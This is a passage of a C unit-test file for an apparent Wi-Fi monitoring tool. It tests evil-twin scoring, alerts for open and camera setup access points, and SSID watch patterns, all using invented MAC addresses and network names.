      {0xe8,0x9c,0x25,0x01,0x02,0x03}, {0xe8,0x9c,0x25,0x0a,0x0b,0x0c},
      11, 11, 600, 0x1111u, 0x2222u, -60, 50, 0,
      ALERT_SEV_WARN, TWIN_W_IE_HASH - TWIN_C_SAME_OUI },
    { "carrier offload SSID, two customers' routers", "Spectrum Mobile",
      {0x80,0xd0,0x4a,0x10,0x20,0x30}, {0xe2,0xdb,0xd1,0x40,0x50,0x60},
      6, 6, 600, 0x1111u, 0x2222u, -60, 50, 0,
      ALERT_SEV_WARN,
      TWIN_W_IE_HASH + TWIN_W_LATE_ARRIVAL - TWIN_C_CARRIER_SSID },
    { "ISP pair at -100 dBm, two beacons", "MyISP-Home",
      {0x00,0x11,0x22,0x33,0x44,0x55}, {0x3c,0x52,0xa1,0x01,0x02,0x03},
      6, 6, 600, 0x1111u, 0x2222u, -100, 2, 0,
      ALERT_SEV_WARN, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH },
    /* Real: a second transmitter. */
    { "two vendors, one band, different vendor IEs", "CorpWiFi",
      {0x00,0x11,0x22,0x33,0x44,0x55}, {0x3c,0x52,0xa1,0x01,0x02,0x03},
      6, 6, 600, 0x1111u, 0x2222u, -60, 50, 0,
      ALERT_SEV_CRIT, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH },
    { "locally administered copy, late, different vendor IEs", "CorpWiFi",
      {0x00,0x11,0x22,0x33,0x44,0x55}, {0x02,0x9a,0x3c,0x71,0x5e,0x08},
      6, 6, 600, 0x1111u, 0x2222u, -60, 50, 0,
      ALERT_SEV_CRIT, TWIN_W_IE_HASH + TWIN_W_LATE_ARRIVAL },
    { "attacker-tool OUI, barely heard", "CorpWiFi",
      {0xa8,0xbb,0xcc,0x01,0x02,0x03}, {0x24,0x0a,0xc4,0x44,0x55,0x66},
      6, 6, 600, 0x1111u, 0x1111u, -100, 1, 0, ALERT_SEV_CRIT, -1 },
    { "attacker-tool OUI under a carrier SSID", "xfinitywifi",
      {0xa8,0xbb,0xcc,0x01,0x02,0x03}, {0x24,0x0a,0xc4,0x44,0x55,0x66},
      6, 6, 600, 0x1111u, 0x1111u, -60, 50, 0, ALERT_SEV_CRIT, -1 },
};

/* Mutations (2026-11-12), each red here and nowhere else in this test:
 *   - the carrier context weight dropped from twin_evidence_score: the
 *     carrier row read CRIT at 55;
 *   - `|| ev.faint` dropped from the CRIT gate: the -100 dBm row read
 *     CRIT at 55.
 * The six one-device rows are #188's first change and were already
 * pinned one by one; they are here so the issue's list reads whole. */
static void test_twin_issue_188_field_pairs_classify(void) {
    time_t t0 = time(NULL) - 3600;
    static sloth_state_t s;
    for (size_t c = 0; c < sizeof(TWIN_CASES) / sizeof(TWIN_CASES[0]); c++) {
        const twin_case_t *tc = &TWIN_CASES[c];
        alerts_clear();
        seed_state(&s);
        add_beacon(&s, tc->ssid, tc->a, "WPA2");
        add_beacon(&s, tc->ssid, tc->b, "WPA2");
        twin_radio(&s, 0, tc->ch_a, t0,             tc->hash_a);
        twin_radio(&s, 1, tc->ch_b, t0 + tc->gap_s, tc->hash_b);
        /* One frame a second over the hour: the earlier half heard
         * steadily, as a late arrival needs (#227). */
        s.beacon_aps[0].frame_count = 3600;
        s.beacon_aps[1].frame_count = tc->frames_b;
        s.beacon_aps[1].signal_dbm  = (int8_t)tc->sig_b;
        if (tc->self_steer) seed_steer(&s, tc->b, tc->a, 3);
        alerts_update(&s);
        int conf = -1;
        int sev = twin_worst(&s, &conf);
        if (sev != tc->want_sev ||
            (tc->want_conf >= 0 && conf != tc->want_conf))
            fprintf(stderr, "    %s: sev %d conf %d, want %d / %d\n",
                    tc->what, sev, conf, tc->want_sev, tc->want_conf);
        ASSERT_EQ(sev, tc->want_sev);
        if (tc->want_conf >= 0) ASSERT_EQ(conf, tc->want_conf);
    }

    /* The deauth-then-twin chain, the issue's other real shape: CRIT on
     * its own key, the copy named and tainted. */
    alerts_clear();
    seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    s.beacon_aps[0].frame_count = s.beacon_aps[1].frame_count = 50;
    chain_flood(&s, real);
    alerts_update(&s);
    int k = chain_alert(&s);
    ASSERT(k >= 0);
    if (k >= 0) ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 1);
    evil_twin_taint_clear();
}

/* `carrier_ssid`: exact names, case folded, context and nothing else.
 *
 * Mutation (2026-11-12): twin_ssid_is_carrier() as a case-sensitive
 * prefix match (strncmp); the "spectrum mobile", "Spectrum Mobile 5G"
 * and "XFINITY-Den" rows went red. With the TWIN_C_CARRIER_SSID line
 * dropped from the scorer, every carrier row went red. */
static void test_twin_carrier_ssid_is_context(void) {
    uint8_t a[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t b[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    static const struct { const char *ssid; int carrier; } N[] = {
        { "Spectrum Mobile",    1 },
        { "spectrum mobile",    1 },
        { "XFINITY",            1 },
        { "attwifi",            1 },
        { "Spectrum Mobile 5G", 0 },
        { "XFINITY-Den",        0 },
        { "Starbucks WiFi",     0 },
        { "HomeNet",            0 },
    };
    time_t now = time(NULL);
    static sloth_state_t s;
    for (size_t i = 0; i < sizeof(N) / sizeof(N[0]); i++) {
        alerts_clear();
        seed_state(&s);
        add_beacon(&s, N[i].ssid, a, "WPA2");
        add_beacon(&s, N[i].ssid, b, "WPA2");
        twin_radio(&s, 0, 6, now - 3600, 0x1111u);
        twin_radio(&s, 1, 6, now - 3000, 0x2222u);
        twin_evidence_t ev;
        ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                      now, &ev), 1);
        if (ev.carrier_ssid != N[i].carrier)
            fprintf(stderr, "    '%s': carrier %d\n", N[i].ssid, ev.carrier_ssid);
        ASSERT_EQ(ev.carrier_ssid, N[i].carrier);
        ASSERT_EQ(ev.context, N[i].carrier ? TWIN_C_CARRIER_SSID : 0);
        /* Context: the pair is still a candidate and the row still
         * stands, at WARN under a carrier name and CRIT otherwise. */
        alerts_update(&s);
        int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
        ASSERT(idx >= 0);
        if (idx < 0) continue;
        ASSERT_EQ((int)s.alerts[idx].sev,
                  N[i].carrier ? (int)ALERT_SEV_WARN : (int)ALERT_SEV_CRIT);
        ASSERT_EQ(strstr(s.alerts[idx].detail, " +carrier SSID") != NULL,
                  N[i].carrier);
    }

    /* A hard signal is not answered by the name: a steer at the pair
     * from an unrelated address carries a carrier-SSID row to CRIT. */
    alerts_clear();
    seed_state(&s);
    uint8_t steerer[6] = {0x5c,0x11,0x22,0x33,0x44,0x55};
    add_beacon(&s, "Spectrum Mobile", a, "WPA2");
    add_beacon(&s, "Spectrum Mobile", b, "WPA2");
    seed_steer(&s, steerer, b, 3);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

/* `faint`: the bounds of "barely heard", and that it moves no weight.
 *
 * Mutations (2026-11-12): `<` for `<=` against TWIN_PROX_FLOOR_DBM; the
 * -92 assertion went red. `<=` for `<` against the beacon floor; the
 * exactly-at-the-floor and the knob-at-1 assertions went red, and so did
 * test_twin_an_ap_that_returns_is_not_a_late_arrival, whose copy is
 * heard on exactly that many. With twin_ap_faint() reading signal_dbm
 * before rssi_max_60s the window-peak assertion went red. */
static void test_twin_faint_bounds(void) {
    uint8_t a[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t b[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    time_t now = time(NULL);
    static sloth_state_t s;
    seed_state(&s);
    add_beacon(&s, "CorpWiFi", a, "WPA2");
    add_beacon(&s, "CorpWiFi", b, "WPA2");
    twin_radio(&s, 0, 6, now - 3600, 0x1111u);
    twin_radio(&s, 1, 6, now - 3000, 0x2222u);
    beacon_ap_t *bb = &s.beacon_aps[1];
    twin_evidence_t ev;
#define FAINT() (twin_evidence_score(&s, &s.beacon_aps[0], bb, now, &ev), \
                 ev.faint)

    bb->frame_count = 50;
    bb->signal_dbm = -92;  ASSERT_EQ(FAINT(), 1);
    bb->signal_dbm = -91;  ASSERT_EQ(FAINT(), 0);
    ASSERT_EQ(ev.confidence, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH);
    bb->signal_dbm = -100; ASSERT_EQ(FAINT(), 1);
    ASSERT_EQ(ev.confidence, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH);  /* no weight */
    /* The window's peak is the reading, not the newest beacon. */
    bb->rssi_min_60s = -100; bb->rssi_max_60s = -80;
    ASSERT_EQ(FAINT(), 0);
    bb->rssi_min_60s = bb->rssi_max_60s = 0;
    bb->signal_dbm = 0;    ASSERT_EQ(FAINT(), 0);   /* unseen */
    bb->signal_dbm = -60;

    bb->frame_count = TWIN_CRIT_MIN_BEACONS_DEFAULT - 1; ASSERT_EQ(FAINT(), 1);
    bb->frame_count = TWIN_CRIT_MIN_BEACONS_DEFAULT;     ASSERT_EQ(FAINT(), 0);
    bb->frame_count = 0;                                 ASSERT_EQ(FAINT(), 0);
    /* Either half. */
    bb->frame_count = 50;
    s.beacon_aps[0].frame_count = 1;                     ASSERT_EQ(FAINT(), 1);
    s.beacon_aps[0].frame_count = 50;

    /* The knob. */
    ASSERT_EQ(tune_set_id(TUNE_TWIN_CRIT_MIN_BEACONS, 1), 1);
    bb->frame_count = 1;                                 ASSERT_EQ(FAINT(), 0);
    ASSERT_EQ(tune_set_id(TUNE_TWIN_CRIT_MIN_BEACONS, 100), 1);
    bb->frame_count = 99;                                ASSERT_EQ(FAINT(), 1);
    tune_reset();
#undef FAINT

    /* On the row: WARN at the same confidence, and named. */
    alerts_clear();
    bb->frame_count = 2;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
        ASSERT_EQ(s.alerts[idx].confidence, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH);
        ASSERT(strstr(s.alerts[idx].detail, " +faint") != NULL);
    }
    alerts_clear();
    bb->frame_count = 50;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[idx].detail, "faint") == NULL);
    }
}

/* ── Open device-onboarding SoftAP (#80) ──────────────────
 *
 * Hand-built beacon_ap rows, no pcap fixtures (agents/AGENTS.md).
 * The four cases the issue's acceptance criteria name, plus the
 * dedup-key and detail shape. */

static void test_open_setup_ap_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x0e};
    add_beacon(&s, "SETUP-A1B2", b, "OPEN");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        /* Stable per BSSID, so a device left in setup mode for an hour
         * is one alert with a rising count, not one per poll. */
        ASSERT(strcmp(s.alerts[i].key, "opensetup:02:0a:0b:0c:0d:0e") == 0);
        /* The operator has to be able to find the thing in the room:
         * the SSID is the only handle most of these devices have. */
        ASSERT(strstr(s.alerts[i].detail, "SETUP-A1B2") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "02:0a:0b:0c:0d:0e") != NULL);
        /* Exposure, not adversary behaviour — see alert_technique(). */
        ASSERT_EQ((int)s.alerts[i].technique[0], 0);
    }
}

static void test_open_setup_ap_covers_the_pattern_table(void) {
    /* One row per table entry. A deleted or mistyped pattern drops an
     * assertion here rather than going quiet on the air. */
    static const char *ssids[] = {
        "SETUP-7F3A",              /* consumer onboarding SSID */
        "HP-Setup>46-M277 Laser",  /* HP printer initial setup */
        "HP-Print-A2-Officejet",   /* HP print/Wi-Fi Direct SoftAP */
        "DIRECT-xy-BRAVIA",        /* Wi-Fi Direct group, unprotected */
        "roborock-vacuum-a01s",    /* robot vacuum in provisioning */
        "NETGEAR_EXT",             /* range extender, unconfigured */
    };
    for (size_t k = 0; k < sizeof(ssids) / sizeof(ssids[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x02,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, ssids[k], b, "OPEN");
        alerts_update(&s);
        if (find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP) < 0)
            printf("    open-setup: no fire for %s\n", ssids[k]);
        ASSERT(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP) >= 0);
    }
}

static void test_open_setup_ap_quiet_on_public_hotspots(void) {
    /* Open by design, and not a device management surface. These are
     * the SSIDs a travelling operator is surrounded by; firing on them
     * is how the rule becomes noise the operator filters out. */
    static const char *ssids[] = {
        "xfinitywifi", "attwifi", "CoxWiFi", "Cox Mobile",
        "Google Starbucks", "CableWiFi", "optimumwifi",
        "SpectrumWiFi", "@Reyee-1234", "Acme Corp_Guest",
    };
    for (size_t k = 0; k < sizeof(ssids) / sizeof(ssids[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x06,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, ssids[k], b, "OPEN");
        alerts_update(&s);
        if (find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP) >= 0)
            printf("    open-setup: false positive on %s\n", ssids[k]);
        ASSERT_EQ(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP), -1);
    }
}

static void test_open_setup_ap_quiet_when_encrypted(void) {
    /* A setup-shaped SSID behind WPA2/WPA3 is a configured device or a
     * protected Wi-Fi Direct group. There is no unauthenticated surface
     * to reach, which is the entire finding. */
    static const char *encs[] = { "WPA", "WPA2", "WPA3", "WEP" };
    for (size_t k = 0; k < sizeof(encs) / sizeof(encs[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x0a,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, "SETUP-A1B2", b, encs[k]);
        alerts_update(&s);
        if (find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP) >= 0)
            printf("    open-setup: fired on %s\n", encs[k]);
        ASSERT_EQ(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP), -1);
    }
}

static void test_open_setup_ap_quiet_on_empty_ssid(void) {
    /* Hidden/broadcast SSID — nothing to match, and a zero-length SSID
     * must not fall through a prefix test into a fire. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x0e,0x00,0x00,0x00,0x00,0x01};
    add_beacon(&s, "", b, "OPEN");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP), -1);
}

static void test_open_setup_ap_quiet_on_ordinary_open_ssid(void) {
    /* The default answer is silence: an open network whose name says
     * nothing about onboarding is not this rule's business. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x0e,0x00,0x00,0x00,0x00,0x02};
    add_beacon(&s, "Airport-Free", b, "OPEN");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP), -1);
}

static void test_open_setup_ap_fires_once_per_bssid(void) {
    /* Two polls, one alert, count 2 — the dedup key has to be stable
     * across ticks or a device left in setup mode floods the ring. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x11};
    add_beacon(&s, "SETUP-A1B2", b, "OPEN");
    alerts_update(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, 2);
    int seen = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_OPEN_SETUP_AP) seen++;
    ASSERT_EQ(seen, 1);
}

/* ── SSID_WATCH: the owner's own patterns (#264) ───────────
 *
 * Hand-built beacon_ap rows and a list set through ssid_watch_set();
 * every name is invented. */

static void watch_list(const char *p1, const char *l1, const char *p2) {
    ssidpat_list_t l;
    memset(&l, 0, sizeof(l));
    if (p1) ssidpat_add(&l, p1, l1);
    if (p2) ssidpat_add(&l, p2, NULL);
    ssid_watch_set(&l);
}

static void test_ssid_watch_fires_with_ssid_and_label(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x21};
    uint8_t c[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x22};
    uint8_t d[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x23};
    watch_list("Heron", "the van", "*Marsh*");
    add_beacon(&s, "Heron-5G", b, "WPA2");
    add_beacon(&s, "Old Marsh Road", c, "OPEN");
    add_beacon(&s, "heron-5G", d, "WPA2");          /* case counts */
    alerts_update(&s);
    alerts_update(&s);
    int n = 0, i = -1, j = -1;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_SSID_WATCH) continue;
        n++;
        if (!strcmp(s.alerts[k].key, "ssidwatch:02:0a:0b:0c:0d:21")) i = k;
        if (!strcmp(s.alerts[k].key, "ssidwatch:02:0a:0b:0c:0d:22")) j = k;
    }
    ASSERT_EQ(n, 2);                                 /* one a BSSID, not one a poll */
    ASSERT(i >= 0);
    ASSERT(j >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT_EQ(s.alerts[i].count, 2);
        ASSERT(strcmp(s.alerts[i].detail,
                      "watched SSID Heron-5G BSSID 02:0a:0b:0c:0d:21 ch 6 "
                      "matches pattern 1: the van") == 0);
    }
    if (j >= 0)                                      /* no label: none shown */
        ASSERT(strcmp(s.alerts[j].detail,
                      "watched SSID Old Marsh Road BSSID 02:0a:0b:0c:0d:22 ch 6 "
                      "matches pattern 2") == 0);
    ssid_watch_set(NULL);
}

/* The pattern is personal and the SSID is public: the alert holds the
 * SSID heard, never the pattern's text. */
static void test_ssid_watch_never_carries_the_pattern_text(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x24};
    watch_list("Zq?x*V7", NULL, NULL);
    add_beacon(&s, "Zq9x-lab-V7", b, "WPA2");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SSID_WATCH);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, "Zq9x-lab-V7") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "Zq?x") == NULL);
        ASSERT(strstr(s.alerts[i].key, "Zq") == NULL);
    }
    ssid_watch_set(NULL);
}

static void test_ssid_watch_quiet_without_a_list_or_a_match(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x25};
    uint8_t h[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x26};
    add_beacon(&s, "Heron-5G", b, "WPA2");
    add_beacon(&s, "", h, "WPA2");                   /* hidden */
    ssid_watch_set(NULL);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SSID_WATCH) < 0);
    watch_list("Marsh", NULL, "*Lake*");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SSID_WATCH) < 0);
    watch_list("Heron", NULL, NULL);                 /* the control: it can fire */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SSID_WATCH) >= 0);
    ssid_watch_set(NULL);
}

/* ── Camera setup-mode SoftAP by SSID (#106 slice 2) ──────
 *
 * Hand-built beacon_ap rows, no pcap fixtures (agents/AGENTS.md).
 * Unlike #80's rule this one is deliberately NOT gated on OPEN — the
 * two largest vendors' setup APs are WPA-protected with a key printed
 * on the device label — so there is a case here asserting it still
 * fires when encrypted, which is the inverse of
 * test_open_setup_ap_quiet_when_encrypted. */

static void test_cam_setup_ssid_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x0e};
    add_beacon(&s, "HAP_123456", b, "OPEN");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT(strcmp(s.alerts[i].key, "camsetup:02:0a:0b:0c:0d:0e") == 0);
        /* The operator has to be able to find the unit: SSID and BSSID
         * are the only handles a camera in setup mode offers. */
        ASSERT(strstr(s.alerts[i].detail, "HAP_123456") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "02:0a:0b:0c:0d:0e") != NULL);
        /* The device class is the whole point of the separate rule. */
        ASSERT(strstr(s.alerts[i].detail, "Hikvision") != NULL);
        /* The detail must report the OBSERVABLE and not infer device
           state. The only input is an SSID prefix on a beacon; nothing
           here sees whether the camera is provisioned, and a configured
           unit advertises this name after a factory reset, during a
           re-pair, or because an installer left the AP on. Review found
           the shipped text claiming "in setup mode: ... not yet joined
           to a WLAN", which the same issue's CAM_WS_DISCOVERY row had
           explicitly refused one slice earlier. Asserted here so the
           wording cannot drift back. */
        ASSERT(strstr(s.alerts[i].detail, "not yet joined") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "in setup mode:") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "setup SSID")     != NULL);
        ASSERT(strstr(s.alerts[i].detail,
                      "provisioning state not observed")    != NULL);
        /* Exposure, not adversary behaviour — see alert_technique(). */
        ASSERT_EQ((int)s.alerts[i].technique[0], 0);
    }
}

static void test_cam_setup_ssid_covers_the_pattern_table(void) {
    /* One row per table entry, with the vendor label the row promises.
     * A deleted, mistyped or relabelled prefix drops an assertion here
     * rather than going quiet on the air. */
    static const struct { const char *ssid; const char *vendor; } cases[] = {
        { "HAP_4A7C21",        "Hikvision" },  /* HAP_ + verification code */
        { "DAP-AMC501A2B3C4",  "Dahua"     },  /* Dahua OEM prefix, Amcrest unit */
        { "EZVIZ_123456789",   "EZVIZ"     },  /* EZVIZ_ + 9-digit serial */
        { "Tapo_Cam_9F3B",     "Tapo"      },  /* Tapo_Cam_ + last 4 of MAC */
    };
    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x02,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, cases[k].ssid, b, "OPEN");
        alerts_update(&s);
        int i = find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID);
        if (i < 0) printf("    cam-setup: no fire for %s\n", cases[k].ssid);
        ASSERT(i >= 0);
        if (i >= 0)
            ASSERT(strstr(s.alerts[i].detail, cases[k].vendor) != NULL);
    }
}

static void test_cam_setup_ssid_fires_when_encrypted(void) {
    /* The design decision, pinned. Hikvision's HAP_ AP and EZVIZ's
     * AP-mode network both want a key that is printed on the device
     * label, so gating on OPEN would make #106's own headline case
     * undetectable. The finding is the provisioning state; the
     * encryption is reported, not used as a gate. */
    static const char *encs[] = { "WPA", "WPA2", "WPA3" };
    for (size_t k = 0; k < sizeof(encs) / sizeof(encs[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x0a,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, "HAP_4A7C21", b, encs[k]);
        alerts_update(&s);
        int i = find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID);
        if (i < 0) printf("    cam-setup: no fire on %s\n", encs[k]);
        ASSERT(i >= 0);
        /* And the cipher reaches the operator, so they can tell a key
         * on the label apart from no key at all. */
        if (i >= 0) {
            char want[24];
            snprintf(want, sizeof(want), "enc %s", encs[k]);
            ASSERT(strstr(s.alerts[i].detail, want) != NULL);
        }
    }
}

static void test_cam_setup_ssid_reports_open_and_unknown_distinctly(void) {
    /* An empty enc means the path that filled the row did not decide.
     * Calling that "OPEN" would invent an unauthenticated surface. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b1[6] = {0x02,0x11,0,0,0,0x01};
    uint8_t b2[6] = {0x02,0x11,0,0,0,0x02};
    add_beacon(&s, "EZVIZ_123456789", b1, "OPEN");
    add_beacon(&s, "DAP-AMC501XYZ",   b2, "");
    alerts_update(&s);
    int open_i = -1, unk_i = -1;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_CAM_SETUP_SSID) continue;
        if (strcmp(s.alerts[k].key, "camsetup:02:11:00:00:00:01") == 0)
            open_i = k;
        if (strcmp(s.alerts[k].key, "camsetup:02:11:00:00:00:02") == 0)
            unk_i = k;
    }
    ASSERT(open_i >= 0);
    ASSERT(unk_i >= 0);
    if (open_i >= 0)
        ASSERT(strstr(s.alerts[open_i].detail, "OPEN, unauthenticated") != NULL);
    if (unk_i >= 0) {
        ASSERT(strstr(s.alerts[unk_i].detail, "enc unknown") != NULL);
        ASSERT(strstr(s.alerts[unk_i].detail, "OPEN") == NULL);
    }
}

static void test_cam_setup_ssid_guardrail_precedes_the_table(void) {
    /* ssid_is_public_hotspot() runs before the pattern table, same
     * ordering #80 uses. Isolating that ordering needs an SSID that
     * matches BOTH, and only the guardrail's `guest` substring rule
     * can do that: every entry in g_open_hotspot_ssids[] is
     * prefix-matched, and no camera prefix is also a hotspot prefix,
     * so "xfinitywifi-HAP_1" is a near-miss for the *prefix* test and
     * says nothing about the guardrail at all. (It was in this test
     * first, and deleting rule_cam_setup_ssid's guardrail line left
     * the suite green — which is why it is gone.)
     *
     * A `guest` token is a deliberate naming act, and under-flagging
     * is the stated preference, so suppressing these is correct. */
    static const char *ssids[] = {
        "HAP_4A7C21-guest", "DAP-AMC501-Guest-WiFi",
        "EZVIZ_123456789_guest", "Tapo_Cam_9F3B guest",
    };
    for (size_t k = 0; k < sizeof(ssids) / sizeof(ssids[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x06,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, ssids[k], b, "OPEN");
        alerts_update(&s);
        if (find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID) >= 0)
            printf("    cam-setup: guardrail bypassed on %s\n", ssids[k]);
        ASSERT_EQ(find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID), -1);
    }
}

static void test_cam_setup_ssid_quiet_on_empty_and_ordinary_ssid(void) {
    /* Hidden/broadcast SSID must not fall through a prefix test, and
     * the default answer for an ordinary name is silence. "Tapo_P100"
     * is the near-miss the trailing underscore in `Tapo_Cam_` exists
     * for: a smart plug is not a camera. */
    static const char *ssids[] = { "", "Airport-Free", "Tapo_P100",
                                   "HAPPY-HOUR", "DAPHNE" };
    for (size_t k = 0; k < sizeof(ssids) / sizeof(ssids[0]); k++) {
        alerts_clear();
        sloth_state_t s; seed_state(&s);
        uint8_t b[6] = {0x0e,0x00,0x00,0x00,0x00,(uint8_t)k};
        add_beacon(&s, ssids[k], b, "OPEN");
        alerts_update(&s);
        if (find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID) >= 0)
            printf("    cam-setup: false positive on \"%s\"\n", ssids[k]);
        ASSERT_EQ(find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID), -1);
    }
}

static void test_cam_setup_ssid_fires_once_per_bssid(void) {
    /* Two polls, one alert, count 2 — a camera left in setup mode for
     * an hour must not flood the ring. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t b[6] = {0x02,0x0a,0x0b,0x0c,0x0d,0x11};
    add_beacon(&s, "HAP_4A7C21", b, "WPA2");
    alerts_update(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, 2);
    int seen = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_CAM_SETUP_SSID) seen++;
    ASSERT_EQ(seen, 1);
}

static void test_cam_setup_ssid_does_not_suppress_open_setup_ap(void) {
    /* The two rules are additive. No shipped camera prefix is also a
     * #80 prefix, so this cannot be asserted on one SSID — stated
     * plainly rather than claimed. What it does assert is that both
     * rules still run in the same pass and neither swallows the
     * other's finding. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t cam[6] = {0x02,0x20,0,0,0,0x01};
    uint8_t gen[6] = {0x02,0x20,0,0,0,0x02};
    add_beacon(&s, "HAP_4A7C21", cam, "WPA2");
    add_beacon(&s, "SETUP-A1B2", gen, "OPEN");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_CAM_SETUP_SSID) >= 0);
    ASSERT(find_alert(&s, ALERT_TYPE_OPEN_SETUP_AP) >= 0);
}

/* ── ONVIF camera via WS-Discovery (#106 slice 1) ─────────
 *
 * The onvif_discovery.c parser has its own hand-built-frame tests in
